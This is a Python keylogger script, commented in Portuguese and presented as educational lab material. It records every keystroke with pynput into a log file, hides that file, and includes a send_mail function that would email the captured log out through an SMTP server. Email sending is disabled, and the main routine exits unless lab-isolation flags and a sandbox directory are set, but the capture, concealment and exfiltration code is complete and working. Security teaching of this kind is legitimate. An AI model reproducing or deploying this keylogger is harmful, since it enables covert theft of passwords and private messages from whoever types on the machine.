#!/usr/bin/env python3
"""Keylogger simulado – educativo.
Captura teclas usando pynput, armazena em arquivo oculto e (opcional) envia por e‑mail.
Não execute em ambiente de produção. Use apenas em VM/Docker.
"""

import os, sys, threading, argparse
from pathlib import Path
from datetime import datetime

# ------------------- Configurações -------------------
LOG_DIR = Path("keylog_data")
LOG_FILE = LOG_DIR / "log.txt"
SEND_EMAIL = False  # envio por e-mail desligado neste material didatico
SMTP_SERVER = "smtp.gmail.com"
SMTP_PORT = 587
SMTP_USER = "seu_email@gmail.com"
SMTP_PASS = "senha_ou_app_password"
RECIPIENT = "destino@example.com"
FORBIDDEN_PATH_PARTS = ("onedrive", "documentos", "documents", "desktop", "area de trabalho")


def sandbox() -> Path:
    """Falha fechado: so devolve um sandbox explicito e fora de pastas pessoais."""
    if os.environ.get("DIO_LAB_ISOLATED") != "1":
        sys.exit("BLOQUEADO: defina DIO_LAB_ISOLATED=1 dentro de uma VM isolada.")
    raw = os.environ.get("DIO_LAB_SANDBOX", "")
    if not raw:
        sys.exit("BLOQUEADO: defina DIO_LAB_SANDBOX para um diretorio de teste.")
    base = Path(raw).expanduser().resolve()
    if not base.is_dir():
        sys.exit("BLOQUEADO: DIO_LAB_SANDBOX nao e um diretorio existente.")
    if any(word in str(base).lower() for word in FORBIDDEN_PATH_PARTS):
        sys.exit("BLOQUEADO: o sandbox nao pode estar em OneDrive/Documentos/Desktop.")
    return base

def hide_file(fp: Path):
    if os.name == "nt":
        os.system(f'attrib +h "{fp}"')
    else:
        hidden = fp.parent / f".{fp.name}"
        fp.rename(hidden)
        return hidden

def send_mail(subject: str, body: str):
    import smtplib
    from email.message import EmailMessage
    msg = EmailMessage()
    msg["From"] = SMTP_USER
    msg["To"] = RECIPIENT
    msg["Subject"] = subject
    msg.set_content(body)
    with smtplib.SMTP(SMTP_SERVER, SMTP_PORT) as s:
        s.starttls()
        s.login(SMTP_USER, SMTP_PASS)
        s.send_message(msg)
    print("[+] Log enviado por e‑mail")

class SimpleKeylogger:
    def __init__(self, path: Path):
        self.path = path
        self.path.parent.mkdir(parents=True, exist_ok=True)
        self.path.touch(exist_ok=True)
        self._stop = threading.Event()

    def on_press(self, key):
        try:
            char = key.char
        except AttributeError:
            char = f"[{key.name}]"
        with self.path.open("a", encoding="utf-8") as f:
            f.write(char)

    def on_release(self, key):
        if key == keyboard.Key.esc:
            self._stop.set()
            return False

    def start(self):
        global keyboard
        from pynput import keyboard
        print("[+] Keylogger iniciado – pressione ESC para parar.")
        with keyboard.Listener(on_press=self.on_press, on_release=self.on_release) as listener:
            listener.join()
        hide_file(self.path)
        print(f"[+] Log salvo (oculto) em {self.path}")
        if SEND_EMAIL:
            body = self.path.read_text(encoding="utf-8")
            subject = f"Keylog {datetime.now().isoformat()}"
            send_mail(subject, body)

def main():
    parser = argparse.ArgumentParser(description="Keylogger simulado, somente em VM isolada.")
    parser.add_argument(
        "--lab-confirm",
        action="store_true",
        help="confirmacao explicita de que este e um laboratorio isolado",
    )
    args = parser.parse_args()
    if not args.lab_confirm:
        sys.exit("BLOQUEADO: use --lab-confirm apenas em VM isolada, com snapshot.")
    if SEND_EMAIL:
        sys.exit("BLOQUEADO: envio por e-mail desativado neste material didatico.")
    base = sandbox()
    global LOG_DIR, LOG_FILE
    LOG_DIR = base / "keylog_data"
    LOG_FILE = LOG_DIR / "log.txt"
    logger = SimpleKeylogger(LOG_FILE)
    logger.start()

if __name__ == "__main__":
    if os.name != "nt" and os.geteuid() == 0:
        sys.exit("Não execute como root")
    main()
